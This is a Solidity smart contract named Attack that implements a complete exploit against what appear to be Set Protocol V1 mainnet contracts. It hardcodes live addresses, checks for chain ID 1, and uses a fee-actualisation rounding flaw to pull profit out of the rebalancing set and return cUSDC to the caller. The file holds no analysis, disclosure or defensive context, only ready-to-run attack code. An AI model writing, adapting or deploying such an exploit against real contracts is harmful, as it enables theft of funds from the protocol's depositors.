// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface ICore {
    function issue(address set, uint256 quantity) external;
    function redeem(address set, uint256 quantity) external;
    function deposit(address token, uint256 quantity) external;
    function withdraw(address token, uint256 quantity) external;
    function internalTransfer(address token, address to, uint256 quantity) external;
}
interface IRebalancingSetToken {
    function actualizeFee() external;
    function unitShares() external view returns (uint256);
    function naturalUnit() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function currentSet() external view returns (address);
    function entryFee() external view returns (uint256);
    function rebalanceState() external view returns (uint8);
}
interface IVault {
    function getOwnerBalance(address token, address owner) external view returns (uint256);
}
interface ISetToken {
    function naturalUnit() external view returns (uint256);
    function getUnits() external view returns (uint256[] memory);
}

/// @notice Atomic Set Protocol V1 RebalancingSetTokenV3 actualizeFee ceil-bump exploit.
/// Caller must approve this contract for `cusdcAmount` raw cUSDC (8 decimals) before calling.
/// The whole attack executes in one transaction and reverts on any mismatch/loss.
contract Attack {
    address constant CORE = 0xf55186CC537E7067EA616F2aaE007b4427a120C8;
    address constant VAULT = 0x5B67871C3a857dE81A1ca0f9F7945e5670D986Dc;
    address constant TRANSFER_PROXY = 0x882d80D3a191859d64477eb78Cca46599307ec1C;
    address constant CUSDC = 0x39AA39c021dfbaE8faC545936693aC917d5E7563;
    address constant RSET = 0xB32c960c46f28059C2B5F1C3eCC2b9DD77aB0aA0;
    address constant BASESET = 0x8eC8CC152af1E680D5ee6D475AA6fcC866191984;

    uint256 public sharesBefore;
    uint256 public sharesAfterFirst;
    uint256 public sharesBeforeSecond;
    uint256 public sharesAfterSecond;
    uint256 public donationD;
    uint256 public baseHeldBefore;
    uint256 public supplyAfterFee;
    uint256 public baseSetMinted;
    uint256 public issuedQ;
    uint256 public startCusdc;
    uint256 public endCusdc;
    uint256 public profitBaseWei;
    uint256 public profitCusdcRaw;

    event AttackResult(
        uint256 sharesBefore,
        uint256 sharesAfterFirst,
        uint256 sharesBeforeSecond,
        uint256 sharesAfterSecond,
        uint256 donationD,
        uint256 baseSetMinted,
        uint256 profitBaseWei,
        uint256 startCusdc,
        uint256 endCusdc,
        uint256 profitCusdcRaw
    );

    function attack(uint256 cusdcAmount, uint256 minProfitWei) external {
        require(block.chainid == 1, "chainid");
        require(IRebalancingSetToken(RSET).entryFee() == 0, "entryFee != 0");
        require(IRebalancingSetToken(RSET).rebalanceState() == 0, "not Default state");
        require(IERC20(CUSDC).transferFrom(msg.sender, address(this), cusdcAmount), "pull cUSDC");
        startCusdc = IERC20(CUSDC).balanceOf(address(this));
        _resetFeeState();
        _phase1(cusdcAmount);
        _phase2(minProfitWei);
        _phase3(minProfitWei);
        uint256 dustBase = IERC20(BASESET).balanceOf(address(this));
        IERC20(CUSDC).approve(TRANSFER_PROXY, 0);
        IERC20(BASESET).approve(TRANSFER_PROXY, 0);
        require(IERC20(CUSDC).transfer(msg.sender, endCusdc), "return cUSDC");
        if (dustBase > 0) require(IERC20(BASESET).transfer(msg.sender, dustBase), "return baseSet dust");
        emit AttackResult(sharesBefore, sharesAfterFirst, sharesBeforeSecond, sharesAfterSecond,
            donationD, baseSetMinted, profitBaseWei, startCusdc, endCusdc, profitCusdcRaw);
    }

    function _resetFeeState() internal {
        uint256 N = IRebalancingSetToken(RSET).naturalUnit();
        sharesBefore = IRebalancingSetToken(RSET).unitShares();
        // Permissionless fee reset before attacker holds any rSet.
        IRebalancingSetToken(RSET).actualizeFee();
        sharesAfterFirst = IRebalancingSetToken(RSET).unitShares();
        supplyAfterFee = IRebalancingSetToken(RSET).totalSupply();
        baseHeldBefore = IVault(VAULT).getOwnerBalance(BASESET, RSET);
        require(supplyAfterFee * sharesAfterFirst >= baseHeldBefore * N, "ceil invariant");
        uint256 r = supplyAfterFee * sharesAfterFirst - baseHeldBefore * N;
        donationD = r / N + 1;
    }

    function _phase1(uint256 cusdcAmount) internal {
        uint256 baseUnit = ISetToken(BASESET).getUnits()[0];
        uint256 baseN = ISetToken(BASESET).naturalUnit();
        uint256 n = cusdcAmount / baseUnit;
        require(n > 0, "n=0");
        baseSetMinted = n * baseN;
        IERC20(CUSDC).approve(TRANSFER_PROXY, type(uint256).max);
        ICore(CORE).issue(BASESET, baseSetMinted);
    }

    function _phase2(uint256 minProfitWei) internal {
        uint256 avail = IERC20(BASESET).balanceOf(address(this));
        require(avail > donationD, "avail<=D");
        uint256 k = (avail - donationD) / sharesAfterFirst;
        require(k > 1, "k<=1");
        k = k - 1;
        require(k > donationD, "k<=D (loss)");
        require(k - donationD >= minProfitWei, "profit<min");
        require(k <= baseHeldBefore + donationD, "k>B+D");
        uint256 N = IRebalancingSetToken(RSET).naturalUnit();
        issuedQ = k * N;
        IERC20(BASESET).approve(TRANSFER_PROXY, type(uint256).max);
        ICore(CORE).issue(RSET, issuedQ);
        ICore(CORE).deposit(BASESET, donationD);
        ICore(CORE).internalTransfer(BASESET, RSET, donationD);
        sharesBeforeSecond = IRebalancingSetToken(RSET).unitShares();
        IRebalancingSetToken(RSET).actualizeFee();
        sharesAfterSecond = IRebalancingSetToken(RSET).unitShares();
        require(sharesAfterSecond == sharesBeforeSecond + 1, "no unitShares bump");
        require(sharesAfterSecond == sharesAfterFirst + 1, "unexpected unitShares");
    }

    function _phase3(uint256 minProfitWei) internal {
        ICore(CORE).redeem(RSET, issuedQ);
        uint256 baseInt = IVault(VAULT).getOwnerBalance(BASESET, address(this));
        ICore(CORE).withdraw(BASESET, baseInt);
        uint256 baseN = ISetToken(BASESET).naturalUnit();
        uint256 totalBase = IERC20(BASESET).balanceOf(address(this));
        require(totalBase >= baseSetMinted + minProfitWei, "baseSet profit<min");
        uint256 redeemQty = (totalBase / baseN) * baseN;
        require(redeemQty >= baseSetMinted, "redeemQty<qtyBase");
        ICore(CORE).redeem(BASESET, redeemQty);
        uint256 cInt = IVault(VAULT).getOwnerBalance(CUSDC, address(this));
        ICore(CORE).withdraw(CUSDC, cInt);
        endCusdc = IERC20(CUSDC).balanceOf(address(this));
        require(endCusdc > startCusdc, "no cUSDC profit");
        profitBaseWei = totalBase - baseSetMinted;
        profitCusdcRaw = endCusdc - startCusdc;
    }
}
